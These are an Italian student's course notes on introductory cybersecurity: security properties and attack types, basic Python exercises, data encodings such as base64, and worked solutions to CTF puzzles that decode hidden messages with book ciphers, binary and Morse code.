---
title: "Cybersecurity semplice (per davvero)"
lang: it
pages: 274
---

# Cybersecurity semplice (per davvero)

![Image on page 1, not described yet](images/e04eeb81b0dd.webp)

![Image on page 1, not described yet](images/120e82502f4f.webp)

## Rovesti Gabriel

**Attenzione**

Il file non ha alcuna pretesa di correttezza; di fatto, è una riscrittura attenta di appunti, slide, materiale sparso in rete, approfondimenti personali dettagliati al meglio delle mie capacità. Credo comunque che, per scopo didattico e di piacere di imparare (sì, io studio per quello e non solo per l’esame) questo file possa essere utile. Semplice si pone, per davvero ci prova.

Thank me sometimes, it won’t kill you that much.

Gabriel

## Lezione 0: Introduzione al corso e alle modalità (Conti e Bianchi)

Sito di riferimento: https://www.math.unipd.it/~conti/teaching/CPP2223/index.html

Professore: Mauro Conti

Assistenti Anno di Corso: Tommaso Bianchi / Pier Paolo Tricorni

Il corso tratta le seguenti tematiche:

- Cryptography
- Ciphers; hash functions; symmetric/asymmetric encryption
- Web Vulnerabilities
- Bad programming practices; injections; language vulnerabilities.
- Reverse Engineering
- Reversing techniques; patching; anti-debug.
- Pawning
- Buffer overflow; defenses; Return Oriented

Programming; Global Offset Table.

Ogni lezione consiste in ~30' di teoria (inutile all’esame, qui comunque ben affrontata) e ~60' di esercizi (in cui gli assistenti forniscono tutti gli aiuti del caso).

L'esame finale ha tre diversi formati, tra i quali gli studenti possono sceglierne uno

- Esame finale:
- Serie di esercizi che coprono gli argomenti del corso.
- Tre esercizi pratici:
- da risolvere solo durante il semestre di corso
- Un progetto di ricerca:
- possibilmente interagendo anche con i ricercatori del gruppo SPRITZ (Security and Privacy Research Group at University of Padua), presieduto da Conti, aiutando i ricercatori del gruppo in qualche progetto esistente (software/hardware/modulo di qualche progetto, normalmente introdotto tramite Moodle) https://spritz.math.unipd.it/

![Image on page 4, not described yet](images/a8a50f0a3622.webp)

Un esempio di attacco famoso è fatto sul Transport Layer Security (TLS), che fornisce autenticazione, privacy e integrità dei dati tra due applicazioni informatiche comunicanti. È il protocollo di sicurezza più diffuso oggi ed è il più adatto per i browser web e altre applicazioni che richiedono lo scambio sicuro di dati in rete. Esso permette di connettersi in modo sicuro, scambiando certificati digitali per assicurarsi chi sono le entità che comunicano.

Un attacco man in the middle (MITM) è un termine generale che indica quando un autore si inserisce in una conversazione tra un utente e un'applicazione, per origliare o per impersonare una delle parti, facendo credere che sia in corso un normale scambio di informazioni.

L'obiettivo di un attacco è rubare informazioni personali, come credenziali di accesso, dettagli del conto e numeri di carta di credito. Gli obiettivi sono tipicamente gli utenti di applicazioni finanziarie, aziende SaaS, siti di e-commerce e altri siti web in cui è richiesto il login.

Approfondimento di esempio reale di sicurezza: TOR Browser https://www.makeuseof.com/how-tor-addresses-work/ https://tor.stackexchange.com/questions/672/how-do-onion-addresses-exactly-work

Approfondimento: Flightradar24 https://www.flightradar24.com/how-it-works

Problemi di sicurezza a dispositivi fisici: https://www.ncbi.nlm.nih.gov/pmc/articles/PMC7340599/ https://stackoverflow.com/questions/4083860/in-computer-security-what-are-covert-and-side-channels https://www.ictsecuritymagazine.com/articoli/stuxnet-iran-2009-il-case-study-per-disarticolare-la-cyberwar/ https://arxiv.org/pdf/2005.07392.pdf

*Cosa significa sicurezza?* Mantenere informazioni di un contesto di interesse difficile da accedere.

1) La sicurezza non è solo "un prodotto" (ad esempio un firewall); è piuttosto un "processo", che deve essere gestito appropriatamente

2) Niente è sicuro al 100% (ne abbiamo bisogno? Quanto costerebbe?)

3) La sicurezza di un sistema equivale alla sicurezza della sua componente meno sicura (regola dell'anello più debole)

4) La sicurezza per oscurità non funziona mai (cryptography by obscurity, nascondere quindi le informazioni)

5) La crittografia è uno strumento potente ma... non basta

6) Non fare affidamento sugli utenti

Proprietà di sicurezza di base

- Riservatezza: per prevenire la divulgazione non autorizzata delle informazioni
- Integrità: per prevenire la modifica non autorizzata delle informazioni
- Disponibilità: per garantire l'accesso alle informazioni
- Autenticazione: a dimostrare l'identità rivendicata può essere l'autenticazione Dati o Entità
- Non ripudio: per prevenire la falsa negazione delle azioni eseguite
- Autorizzazione: cosa può fare un utente
- Auditing: per registrare in modo sicuro le prove delle azioni eseguite
- Tolleranza agli attacchi: capacità di fornire un certo grado di servizio dopo guasti o attacchi
- Disaster Recovery: possibilità di ripristinare uno stato sicuro
- Key-recovery (è il tentativo di un avversario di recuperare la chiave crittografica di uno schema di cifratura. Normalmente ciò significa che l'attaccante dispone di una o più coppie di messaggi in chiaro e del corrispondente testo cifrato.)
- Key-escrow (tecnica mediante la quale la chiave necessaria a decriptare dei dati criptati è conservata con un acconto di garanzia da terze parti in modo che, in particolari situazioni, possa essere recuperata per avere accesso a quei dati anche se coloro che hanno cifrato i dati non vogliono renderla disponibile)
- Digital Forensics

Esempi di meccanismi di sicurezza sono i seguenti:

- Numeri casuali (ad es. per i vettori di inizializzazione)
- Numeri pseudo casuali
- Crittografia/Decrittografia
- Funzioni hash
- Catena hash (invertita)
- Codice di integrità del messaggio (MIC)
- Codice di autenticazione dei messaggi (MAC e HMAC)
- Firme digitali
- Protocolli di scambio di chiavi (stabilimento)
- Protocolli di distribuzione delle chiavi
- Marcatura temporale

Tipi di attacco:

- Passivo: l'attaccante può leggere solo qualsiasi informazione
- TEMPEST (intelligenza del segnale), che si riferisce allo spionaggio di sistemi informatici attraverso 5 emanazioni, inclusi segnali radio o elettrici, suoni e vibrazioni non intenzionali.
- Sniffing dei pacchetti
- Attivo: l'attaccante può leggere, modificare, generare, distruggere qualsiasi informazione

## Lezione 1 e 2: Panoramica generale (Conti)

*Sicurezza informatica*: protezione offerta a un sistema informativo automatizzato al fine di raggiungere gli obiettivi applicabili di preservare l'integrità, la disponibilità e la riservatezza delle risorse del sistema informativo (include hardware, software, firmware, informazioni/dati software, firmware, informazioni/dati e telecomunicazioni).

*Sfide*

![Image on page 6, not described yet](images/35d268522892.webp)

1. non è semplice

2. bisogna considerare i potenziali attacchi

3. le procedure utilizzate sono controintuitive

4. coinvolgono algoritmi e informazioni segrete

5. bisogna decidere dove impiegare i meccanismi

6. battaglia d'ingegno tra attaccante e amministratore

7. non si percepiscono i vantaggi finché non si fallisce

8. richiede un monitoraggio regolare

9. troppo spesso un ripensamento

10. considerato un ostacolo all'utilizzo del sistema

Ci possono essere una serie di rischi, tale che cercando di introdurre delle contromisure, si possa in qualche modo avere un problema nel corso del tempo; queste dovranno essere aggiornata.

*Risorsa di sistema*: con le vulnerabilità può:

- essere corrotta (perdita di integrità)
- diventare non disponibile (perdita di confidenzialità)
- diventare non disponibile (perdita di disponibilità)

Gli *attacchi* sono minacce portate avanti e possono essere

- passivi
- attivi
- insider, problemi interni ad un’organizzazione
- outsider, tutto ciò che viene da fuori, esterno a noi

Occorre adottare delle *contromisure*, quindi i mezzi utilizzati per affrontare gli attacchi alla sicurezza basati su tre principi cardine:

- prevenire (cercando di evitare che gli attacchi esistano)
- rilevare
- recuperare

Questo può portare a nuove vulnerabilità ed avrà una vulnerabilità residua

L'obiettivo è quello di minimizzare il rischio, dati i vincoli.

Possono essere collegati dei problemi, quali:

![Image on page 7, not described yet](images/19ac72d20b18.webp)

- divulgazione non autorizzata
- esposizione, intercettazione, inferenza, intrusione
- inganno/deception
- mascherata, falsificazione, ripudio
- distruzione
- incapacità, corruzione, ostruzione
- usurpazione
- appropriazione indebita, uso improprio

Si cerca di controllare l’accesso e l’identificazione alla risorsa, tale che non succeda nulla di inaspettato tra i *peers*, sia da un punto di vista software (injection, eavesdropping, ecc.) che hardware (compromettendo fisicamente la macchina)

Similmente, possono esserci degli attacchi relativi alla sicurezza della rete, che possono essere classificati come passivi o attivi.

Gli attacchi *passivi* sono costituiti da intercettazioni (eavesdropping):

- la divulgazione del contenuto dei messaggi
- l'analisi del traffico
- sono difficili da rilevare, quindi si cerca di prevenire

Gli attacchi *attivi* modificano/falsificano i dati:

- masquerade (Un attacco mascherato è un attacco che utilizza una falsa identità, ad esempio un'identità di rete, per ottenere un accesso non autorizzato alle informazioni del computer personale attraverso un'identificazione di accesso legittima. Se un processo di autorizzazione non è completamente protetto, può diventare estremamente vulnerabile a un attacco masquerade)
- replay (Un attacco replay si verifica quando un criminale informatico origlia una comunicazione di rete sicura, la intercetta e poi la ritarda o la reinvia in modo fraudolento per indurre il destinatario a fare ciò che l'hacker desidera)
- modifica
- Denial of Service (DoS) (Un attacco denial-of-service (DoS) si verifica quando gli utenti legittimi non sono in grado di accedere a sistemi informativi, dispositivi o altre risorse di rete a causa delle azioni di un attore malintenzionato della minaccia informatica.
- Difficile da prevenire, quindi da rilevare

Ci sono anche dei requisiti funzionali di sicurezza, quali:

- Misure tecniche:
- controllo degli accessi; identificazione e autenticazione; protezione del sistema e delle comunicazioni; integrità del sistema e delle integrità delle informazioni
- Controlli e procedure di gestione
- consapevolezza e formazione; audit e responsabilità; certificazione, accreditamento e valutazioni di sicurezza; valutazioni di sicurezza; pianificazione di emergenza; manutenzione; protezione fisica e ambientale; pianificazione; sicurezza del personale; valutazione del rischio ; acquisizione di sistemi e servizi
- Sovrapposizione di competenze tecniche e gestionali:
- gestione della configurazione; risposta agli incidenti; protezione dei media

La strategia da un punto di vista di sicurezza si basa su alcuni punti:

- Specificazione/politica (policies)
- Cosa dovrebbe fare lo schema di sicurezza?
- Codificare in politiche e procedure
- Attuazione/meccanismi (implementazioni delle politiche e verificare siano rispettate)
- Come si attua il meccanismo di sicurezza?
- Prevenzione, rilevamento, risposta, recupero
- Correttezza/assicurazione
- Funziona davvero?
- Garanzia, valutazione

Viene raccomandato Ubuntu o comunque una distribuzione Linux per fare il corso.

Ad ogni lezione vengono date le challenges, sfide nel trovare le *flag* (CTF), codice/programma con vulnerabilità di sicurezza per cui, sfruttandola, si ottiene una flag.

Ciascun set di esercizi si concentra su una specifica vulnerabilità di sicurezza, con diversi livelli di sicurezza; comunque, ci sono gli assistenti.

Per cui:

1) viene data una challenge

2) si identifica l’area di applicazione

3) si definisce un set di vulnerabilità adatte

4) si impara anche da Google come fare

5) si ripete finché non si risolve a. spesso ci sono vari modi di risolvere un problema

## Esercizi Lezione 2

*Piccolo disclaimer* Essendo che gli esercizi sono fatti in Python 3, magari nei lab esiste Python 2. Per poter eseguire un programma, normalmente da linea di comando si ha *python (file.py)*. Per attivare l’esecuzione sicura con Python 3, si ha il comando *python3 (file.py)*.

1) Esercizio 1: Testo e soluzione

Testo

*You are asked to define a Python code that, given a string,* *prints a string with all the letters shifted by 2.*

*For example,* *input = 'abc'* *output = 'cde'*

Soluzione *input = 'abc'* *key = 2* *\#solution 1* *output1 = ' ' \#copy* *for i in range(len(input)):* *output1 += chr(ord(input\[i\]) + key)* *print(output1)* *\#solution 2* *output2 = ' '* *for c in input:* *output2 += chr(ord(c) + key)* *print(output2)* *\#solution 3* *output3 = ' '.join(\[chr(ord(c) + key) for c in input\])* *print(output3)*

Si noti la scrittura equivalente a titolo di chiarezza: \[str(i) for i in mybin\] Crea una lista in cui itera su ogni elemento *str(i)* dentro *mybin* .join((str(i) for i in mybin)) Esegue il join della stringa *str(i)* direttamente dentro *mybin*

```
La scrittura del tipo newlist = [expression for item in iterable if condition == True]
```

viene chiamata in Python come *list comprehension*, ed offre una sintassi breve basata su una lista esistente. Alternativamente, la sintassi può essere anche come *expression – condition – for loop*.

Note:

- La funzione *chr()* di Python accetta un argomento intero e restituisce la stringa che rappresenta un carattere in quel punto di codice. Poiché la funzione *chr()* prende un argomento intero e lo converte in carattere, esiste un intervallo valido per l'input
- La funzione *ord()* restituisce il numero che rappresenta il codice Unicode di un carattere specificato.
- Il metodo *join()* prende tutti gli elementi di un oggetto iterabile e li unisce in una stringa. È necessario specificare una stringa come separatore.

2) Esercizio 2: Testo e soluzione

Testo

*Define a simple calculator.*

*The user uses the terminal, and it has three variables.*

- *input1: first integer number*
- *input2: second integer number*
- *type of operation: a number associated to the operation* *(e.g., 0 for the addition)*

Soluzione *import argparse \#parsing arguments* *parser = argparse.ArgumentParser()* *parser.add\_argument("--x1", type = int) \# adding the first two arguments and the operation to the parser* *parser.add\_argument("--x2", type = int)* *parser.add\_argument("--y", type = int)* *args = parser.parse\_args() \#parsing all together* *def main():* *\#get the arguments* *x1 = args.x1* *x2 = args.x2* *operation = args.y* *\#adding f before the " allows you to insert variables* *\#inside the string* *print(f"x1={x1}\\tx2={x2}")* *\#Interpret the operation* *if operation == 0:* *print(f"Addition={x1 + x2}")* *elif operation == 1:* *print(f"Subtraction={x1 - x2}")* *elif operation == 2:* *print(f"Multiplication={x1 \* x2}")* *if operation == 3:* *print(f"Division={x1 / x2}")* *if \_\_name\_\_ == '\_\_main\_\_':* *\#usage example: python solution.py --x1 1 --x2 2 --y 3* *main()*

Altra possibile soluzione: *import argparse* *import sys* *parser = argparse.ArgumentParser(description='Process two inputs and use an operation')* *parser.add\_argument("--input1", type=int, help="first integer number")* *parser.add\_argument("--input2", type=int, help="second integer number")* *operation = parser.add\_argument("--operation", type=int, help="operation to be performed: 1 for addition,* *2 for subtraction, 3 for multiplication, 4 for division")* *args = parser.parse\_args()* *if args.operation == 1:* *print(args.input1+args.input2)* *elif args.operation == 2:* *print(args.input1-args.input2)* *elif args.operation == 3:* *print(args.input1\*args.input2)* *elif args.operation == 4:* *print(args.input1/args.input2)* *else:* *print("Invalid operation")* *\# execution command in terminal* *\# python ex2.py --input1 1 --input2 2 --operation 3*

Note:

- Il modulo *argparse* semplifica la scrittura di interfacce a riga di comando di facile utilizzo. Il programma definisce gli argomenti che richiede e argparse si occuperà di analizzare tali argomenti da *sys.argv*. Inoltre, il modulo argparse genera automaticamente messaggi di aiuto e di utilizzo ed emette errori quando l'utente fornisce al programma argomenti non validi.
- Questo serve a definire chiaramente le variabili utilizzate in un array *args* tale da predefinirsi i parametri che si devono utilizzare

3) Esercizio 3: Testo e soluzione

Testo

*Define a randomic password generator.*

*The password should contain 10 characters.*

*Type of characters: alphanumeric*

Soluzione *import random* *import string* *\# define the vocabulary* *vocabulary = list(string.ascii\_letters) + list(string.digits)* *\# if you uncomment the following line, you allow the reproducibility (random characters)* *\#random.seed(123)* *\# set final variable* *password = ' '* *\# define number of iterations* *password\_size = 10* *for i in range(password\_size):* *\# shuffle the vocabulary* *random.shuffle(vocabulary)* *\# update the password. We take the first element of the vector (at index 0, as we know)* *password += vocabulary\[0\]* *print(f"Password generated=\\t{password}") \#\\t stays for “tab”, as you might have guessed*

Altra soluzione *import random* *import string* *def password\_generator():* *password = ""* *for i in range(10):* *password += random.choice(string.ascii\_letters + string.digits)* *return password* *print(password\_generator())*

Note:

- Il metodo *seed()* serve a inizializzare il generatore di numeri casuali. Il generatore di numeri casuali ha bisogno di un numero da cui partire (un valore di seme), per poter generare un numero casuale.
- Importiamo *string* per prenderci tutti i caratteri Ascii e i numeri 21/10/2022 - Lezione 3: Codifica/Encoding (Conti)

La codifica delle informazioni è fondamentale, in maniera tale da poter standardizzare i dati e poter con essi interagire. Perché codificare i dati?

- Trasformare i dati in modo che possano essere consumati correttamente (e in modo sicuro) da un altro tipo di sistema.
- L'obiettivo non è quello di mantenere segrete le informazioni. Ad esempio, le chiavi non sono necessarie.
- La codifica può essere facilmente invertita. È facile riconoscere una strategia di codifica.
- La decodifica è l'operazione inversa.

Non parliamo di codifica, ma di criptaggio (encoding and encryption):

- Il criptaggio intende nascondere le informazioni, affinché nessun altro capisca (intercettando o “in the middle”) cosa si stia trasmettendo
- La codifica, invece, non intende nascondere le informazioni, in quanto sono sempre visibili; intende semplicemente una differente interpretazione

Alcuni esempi di codifica:

- base64 è un sistema di codifica che consente la traduzione di dati binari in stringhe di testo ASCII, rappresentando i dati sulla base di 64 caratteri ASCII diversi.
- Molto tipico del web in cui la lunghezza dei messaggi finali è *sempre* un multiplo di 4 (tale che, in un messaggio, si ricavino sempre 4 byte in vari modi)
- Possiede un alfabeto unico:
- \[A-Z, a-z, 0-9, +, /, =\]
- 0 = A, 1 = B, …, 26 = a, 27 = b, …

![Image on page 12, not described yet](images/ec0253960228.webp)

- 52 = 0, 53 = 1, …, 62 = +, 63 = /
- Padding
- Spesso finisce con “==” oppure con “=”

Some examples are:

- pleasure -\> cGxlYXN1cmU=
- leasure -\> bGVhc3VyZQ==
- easure -\> ZWFzdXJl
- asure -\> YXN1cmU=
- sure -\> c3VyZQ==

Il meccanismo Base64 utilizza 64 caratteri per la codifica. Questi caratteri sono costituiti da:

- 10 valori numerici: cioè 0,1,2,3,...,9
- 26 alfabeti maiuscoli: A,B,C,D,...,Z
- 26 alfabeti minuscoli: a,b,c,d,...,z
- 2 caratteri speciali (questi caratteri dipendono dal sistema operativo): ad esempio +,/

I passaggi per codificare una stringa con l'algoritmo base64 sono i seguenti:

- Contare il numero di caratteri di una stringa. Se non è un multiplo di 3, allora lo si riempie con caratteri speciali (ad es. =) per renderlo multiplo di 3.
- Infatti, il segno di uguale viene messo per inserire un padding speciale di caratteri per rendere una stringa multiplo di 3 e poi renderla stampabile con 4 caratteri stampabili in ASCII. Spesso il segno è alla fine, ma non sempre.
- Convertire la stringa in formato binario ASCII a 8 bit utilizzando la tabella ASCII.
- Dopo la conversione in formato binario, dividere i dati binari in pezzi da 6 bit.
- Convertire i pezzi di dati binari a 6 bit in numeri decimali.
- Convertire i decimali in stringhe secondo la tabella degli indici base64. Questa tabella può essere un esempio, ma come ho detto, 2 caratteri speciali possono variare.
- Ora abbiamo la versione codificata della stringa di input.

Facciamo un esempio: convertire la stringa THS in stringa con codifica base64.

- Conta il numero di caratteri: è già un multiplo di 3.
- Convertire in formato binario ASCII a 8 bit. Abbiamo ottenuto (T)01010100 (H)01001000 (S)01010011
- Dividere i dati binari in pezzi da 6 bit. Abbiamo ottenuto 010101 000100 100001 010011
- Convertire i dati binari a 6 bit in numeri decimali: abbiamo ottenuto 21 4 33 19.
- Convertire i decimali in stringhe secondo la tabella degli indici base64. Abbiamo ottenuto VEhT

Esempio importante: https://www.base64encode.org/

Si vede che, prendendo per esempio una stringa come *pleasure*, togliendo l’ultima lettera, viene aggiunta nella codifica a Base64 il segno “=” quando la stringa non è in formato multiplo di 3, trattandola quindi in suddivisione come multiplo di 4.

Suggerisco *pleasur – pleasu – pleas – plea*

- Esadecimale versione semplificata del binario che raggruppa cifre, è un sistema numerico posizionale in base 16, cioè che utilizza 16 simboli invece dei 10 del sistema numerico decimale tradizionale.

Esso è simile a base64, con un alfabeto formato da \[A-F, 0-9\].

È molto usato per rappresentare indirizzi MAC (quelli univoci della scheda di rete di un dispositivo per identificarlo) e i dump di memoria (processo che consiste nel prendere tutte le informazioni contenute nella RAM e scriverle su un'unità di archiviazione. Gli sviluppatori usano comunemente i dump della memoria per raccogliere informazioni diagnostiche al momento di un arresto anomalo, per aiutarli a risolvere i problemi e a saperne di più sull'evento).

- Uuencoding codifica da binario a testo per UNIX per i sistemi di e-mail

Essendo UNIX, inizia *sempre* con la keyword *begin* seguito dal *mode* (che specificano le modalità di accesso ai file tramite dei numeri, es. 600 permette di modificare un file seguito da *chmod*) e finisce *sempre* con la coppia ‘ (singolo apice/apostrofo) ed *end*.

![Image on page 13, not described yet](images/77c195236a92.webp)

Quando si analizzano i dati, questi potrebbero essere rappresentati in una codifica sconosciuta.

Come identificare la codifica corretta?

- esperienza (si riconosce praticandone spesso)
- alfabeto (sulla base delle osservazioni precedenti)
- pattern (stringhe ripetute o qualcosa che si ripete in modo diverso dal normale)
- origine dei dati (in base alla provenienza, si può intuire il contesto)

1) Valley of Fear: Testo, aiuti e soluzione

Testo

*The hard drive may be corrupted, but you were able to recover a small chunk of text (see "book.txt").* *Scribbled on the back of the hard drive is a set of mysterious numbers. Can you discover the meaning behind* *these numbers? (1, 9, 4) (4, 2, 8) (4, 8, 3) (7, 1, 5) (8, 10, 1)*

Viene dato quindi un file txt “book.txt”, generico file di testo con una serie di parole tratte da un libro. Da questa lezione iniziano ad essere inclusi degli “hints”, quindi degli aiuti/suggerimenti per cercare di trovare la soluzione.

Aiuti:

*1)* How are poems and books organized? Then, have a look at how the challenge is “organized”. This should help you to understand the meaning of the triplet *\<num1, num2, num3\>*

2) There is a mapping between each number triplet position and the “text organization”.

Soluzione

Il suggerimento ci dice che ognuno di questi tre numeri potrebbe rappresentare una parola in un messaggio. Ci sono 9 paragrafi in *book.txt* con un massimo di 17 righe. L'intuizione è che ogni tripla utilizzi il seguente schema per decodificare una parola:

*(1, 9, 4) = (paragrafo, riga, parola)*

Seguendo l'intuizione di cui sopra, otteniamo: (1, 9, 4) === the (4, 2, 8) === flag (4, 8, 3) === is (7, 1, 5) === Ceremonial (8, 10, 1) === plates

La flag è: “The flag is Ceremonial plates.”

Scrivendo una soluzione sotto forma di script Python: \#The hard drive may be corrupted, but you were able to recover a small chunk of text (see "book.txt"). \#Scribbled on the back of the hard drive is a set of mysterious numbers. Can you discover the meaning behind these numbers? (1, 9, 4) (4, 2, 8) (4, 8, 3) (7, 1, 5) (8, 10, 1) *keys = \[(1, 9, 4), (4, 2, 8), (4, 8, 3), (7, 1, 5), (8, 10, 1)\]* *with open("book.txt") as book:* *text = book.read()* \#read the content *paragraphs = \[p.split("\\n") for p in text.split("\\n\\n")\]* \#split the content into paragraphs and breaking the lines \#saving the words from paragraph into a list \#using the lambda function to define inline \#a function to search inside the paragraphs and splitting the spaces in between *words = list(map(lambda p: list(map(lambda s: s.split(" "), p)), paragraphs))* \#split the paragraphs into sentences *flag = " ".join(words\[key\[0\] - 1\]\[key\[1\] - 1\]\[key\[2\] - 1\] for key in keys)* \#get the words from the keys array \[i-1\] to avoid going out of bounds *print(flag)*

2) Sherlock: Testo, aiuti e soluzione

Testo

*Sherlock has a mystery in front of him. Help him to find the flag.*

Viene dato anche qui un file txt “challenge.txt” contenente l’intero libro “The Adventures of Sherlock Holmes” in versione txt del 1999, codificato in Ascii.

Aiuti:

1) This is a longer text. In CTF, and in general, in security assessment, we need to carefully look at everything! As you might notice (?), there are some upper characters. These upper characters compose a hidden message. Try to retrieve them, and then print them!

2) You retrieved a secret message (if not, you need to use the previous hint). The message is a binary message: maybe if you convert it in proper 8-digit size binary numbers (e.g., 10010000 10011010), you can then convert it -- somehow (?) -- to a proper ASCII message.

Soluzione

La prima cosa da fare è notare che ci sono alcuni caratteri maiuscoli; quindi, possiamo aprirli e filtrarli (si può usare un qualsiasi editor di testo per farlo, loro suggeriscono Python usando il codice che segue) *import os* \# open the text file and read its content *with open('challenge.txt', 'r') as file:* *challenge = file.read()* \# take the uppercase letters *insight=' '.join(\[c for c in challenge if c.isupper()\])* \# we filter them and take only the upper ones *print(insight)*

L'output è una stringa con una serie di "ZERO" e "ONE". Possiamo prima convertirli nella loro rappresentazione numerica. *insight = insight.replace('ZERO', '0')* *insight = insight.replace('ONE', '1')*

Possiamo poi osservare la lunghezza di questa nuova stringa: è un multiplo di 8. La nuova intuizione è che questa stringa rappresenta una serie di caratteri Unicode scritti in binario. È sufficiente invertire il processo, riconvertendo il tutto in caratteri unicode (da cui le moltiplicazioni per 8 con il 2) e ciclando iterativamente, quindi stampando. *result=' '.join(chr(int(insight\[i\*8:i\*8+8\],2)) for i in range(len(insight)//8))* \#here, we do cycle iterating the text, flooring it by 8 characters and taking each group of 8 bytes as binary *print(result)*

E la flag viene trovata:

*BITSCTF{h1d3\_1n\_pl41n\_5173*

Altra soluzione: *s=' '* *with open('challenge.txt', 'r') as file:* *challenge = file.read()* *for i in challenge:* \#Checking if the character is a letter *if i.isupper():* \#there are some uppercase letters, so we take them out *s=s+i* *s=s.replace('ZERO', '0') .replace('ONE', '1')* \#replacing ZERO and ONE with 0 and 1 \#print(s) \#here we do have a string printed like '010000100100...' \#the idea is having the string 's' and taking each 8 bytes as one and converting them into letters \#so, we must split the string into 8 bytes chunks, then convert them into letters \#and finally print the flag *for i in range(0, len(s), 8):* \#the idea is iterating starting from '0', going up until the end of the string and taking each 8 bytes as one \#chr() function is used to get a string representing of a character which points to a Unicode code integer. \#then we go ahead up until the last ' ' (so, it ends at the last space character) *print(chr(int(s\[i:i+8\], 2)), end='')* \#2 is for binary and “end” is for formatting after each character

```
#BITSCTF{h1d3_1n_pl41n_5173}
```

3) Ultraencoded: Testo, aiuti e soluzione

Testo

*Fady didn't understand well the difference between encryption and encoding,* *so instead of encrypting some secret message to pass to his friend, he* *encoded it!*

*The flag should be in the format: ALEXCTF*

Viene dato un file senza estensione chiamato “zero\_one” composto solamente da molte stringhe sequenziali ZERO ONE ZERO ONE….

Aiuti:

1) The challenge here is to understand in which type of encoding is the message. You should see it as an onion, there are multiple encoding strategies on top of previous encoding steps! You should reverse the encoding path.

Soluzione

Possiamo iniziare aprendo il file e convertendo le stringhe nel loro formato numerico, come nell'esercizio precedente. Si noti che qui ci sono spazi aggiuntivi da rimuovere. \# Aprire il file *with open('zero\_one', 'r') as file:* *input = file.read()* \# sostituire gli zeri e gli uni nella rappresentazione numerica *input = input.replace('ZERO', '0')* *input = input.replace('UNO', '1')* *input = input.replace(' ', '') \# eliminare gli spazi aggiuntivi* \# eliminare gli spazi prima e dopo l’inizio della stringa *input = input.strip()*

Seguendo i passi dell'esercizio due, convertiamo la stringa dalla rappresentazione binaria in Ascii.

*result=' '.join(chr(int(input\[i\*8:i\*8+8\],2)) for i in range(len(input)//8))*

Si può notare che ci sono alcuni caratteri strani: è il codice MORSE. Si va a definire quindi una struttura *dict/dizionario* in Python, implementato come la struttura dati *map*, quindi con una serie di coppie chiavevalore. La struttura generica è così composta:

```
d = {
```

*\<key\>: \<value\>,* *\<key\>: \<value\>,* *.* *.* *.* *\<key\>: \<value\>*

Prima, però, a seguito della decodifica e della stampa di *result*, si può notare che gli ultimi caratteri sono “==” e quindi, eseguo una decodifica da base64 ad Ascii come segue: *import base64* *decoded = base64.b64decode(result).decode('ascii')* *print(decoded)*

Mi definisco quindi una map per il codice MORSE come segue: \# the output is a morse code *alpha2morse = {'A': '.-', 'B': '-...', 'C': '-.-.',* *'D': '-..', 'E': '.', 'F': '..-.',* *'G': '--.', 'H': '....', 'I': '..',* *'J': '.---', 'K': '-.-', 'L': '.-..',* *'M': '--', 'N': '-.', 'O': '---',* *'P': '.--.', 'Q': '--.-', 'R': '.-.',* *'S': '...', 'T': '-', 'U': '..-',* *'V': '...-', 'W': '.--', 'X': '-..-',* *'Y': '-.--', 'Z': '--..',* *'0': '-----', '1': '.----', '2': '..---',* *'3': '...--', '4': '....-', '5': '.....',* *'6': '-....', '7': '--...', '8': '---..',* *'9': '----.' }*

A questo punto, faccio un reverse sulle coppie chiave-valore degli elementi della mappa e poi converto il Morse a stringa, stampando: \#reversing morse map we use a dictionary (which uses a key-value mapping and the {}, curly brackets) \#iterating the reverse (key/value instead of value/key inside all the Morse map items) *morse2alpha = {value:key for key,value in alpha2morse.items()}* \#convert morse to string we get the ith character of the corresponding string word and then print it *decoded2 = ' '.join(morse2alpha.get(i) for i in decoded.split())* *print(decoded2)*

In ultimo, ecco la flag:

*ALEXCTFTH15O1SO5UP3RO5ECR3TOTXT*

Altra soluzione (più compatta) \#Fady didn't understand well the difference between encryption and encoding, \#so instead of encrypting some secret message to pass to his friend, he \#encoded it! \#The flag should be in the format: ALEXCTF *import base64* *with open("zero\_one", 'r') as file:* *file = file.read()* \#We have a file with ‘ZERO ONE ZERO ONE …’ so, we convert them into numbers and cut off the spaces \#(as you can see, it’s possible to concatenate all of the replace functions into a line as did here) *file = file.replace('ZERO', '0').replace('ONE', '1').replace(' ', '')* *file = file.strip()* \#strip() function removes spaces at the beginning and at the end of the string *flag = ' '* \#here we do have a string printed like '010000100100...' \#so, we need what we did in the previous challenge (taking each block of 8 bytes, converting them in \#binary and then joined in the “flag” string; we must do this, otherwise we miss the first string) *for i in range(0, len(file), 8):* *flag=' '.join(\[flag, chr(int(file\[i:i+8\], 2))\])* \#now, we do have a string like “ahsgdjsb…. =”; notice it ends with an ‘=’ sign, so it should be a base64 one *decoded\_flag=base64.b64decode(flag)* \#remember *import base64* and then decode it *print(decoded\_flag)* \#here the string printed is as the following: \#b'.- .-.. . -..- -.-. - ..-. - .... .---- ..... --- .---- ... --- ..... ..- .--. ...-- .-. --- ..... . -.-. .-. ...-- - --- - -..- -' \#we need to decode it using morse code, cause the -.-.- pattern is typical of that encoding \#The Morse Code has many characters, so we need to define a map of morse code \#Then we need to split the string into words, then translating and lastly finding the flag

```
morse_code = {
```

*'.-': 'A', '-...': 'B', '-.-.': 'C', '-..': 'D', '.': 'E', '..-.': 'F',* *'--.': 'G', '....': 'H', '..': 'I', '.---': 'J', '-.-': 'K', '.-..': 'L',* *'--': 'M', '-.': 'N', '---': 'O', '.--.': 'P', '--.-': 'Q', '.-.': 'R',* *'...': 'S', '-': 'T', '..-': 'U', '...-': 'V', '.--': 'W', '-..-': 'X',* *'-.--': 'Y', '--..': 'Z', '.----': '1', '..---': '2', '...--': '3',* *'....-': '4', '.....': '5', '-....': '6', '--...': '7', '---..': '8',* *'----.': '9', '-----': '0', '': ' '*

\#now we need to find the couple of characters, convert them into bytes \#and then decode them into ascii; we look for the flag inside the b64 decoded string, to find \#the matching value between key and position inside the morse map *flag = ' '* *for i in decoded\_flag.decode('ascii').split():* \#split the string into ascii words *flag = ' '.join(\[flag, morse\_code\[i\]\])* \#join the characters to form the flag *print(flag)* *\#* *ALEXCTFTH15O1SO5UP3RO5ECR3TOTXT*

Ulteriore soluzione (ancora più compatta) \[cfr. https://0xd13a.github.io/ctfs/alexctf2017/ultracoded/\] *from pwn import \** \#imported because here is used the *b64d* function *import morse\_talk as mtalk* \#library to read morse code *with open('zero\_one', 'r') as f:* *data = f.read().translate(None, ' \\n')* *data = data.replace("ZERO","0").replace("ONE","1")* *data = b64d(''.join(chr(int(data\[i:i+8\], 2)) for i in xrange(0, len(data), 8)))* *data = mtalk.decode(data)* *print data*

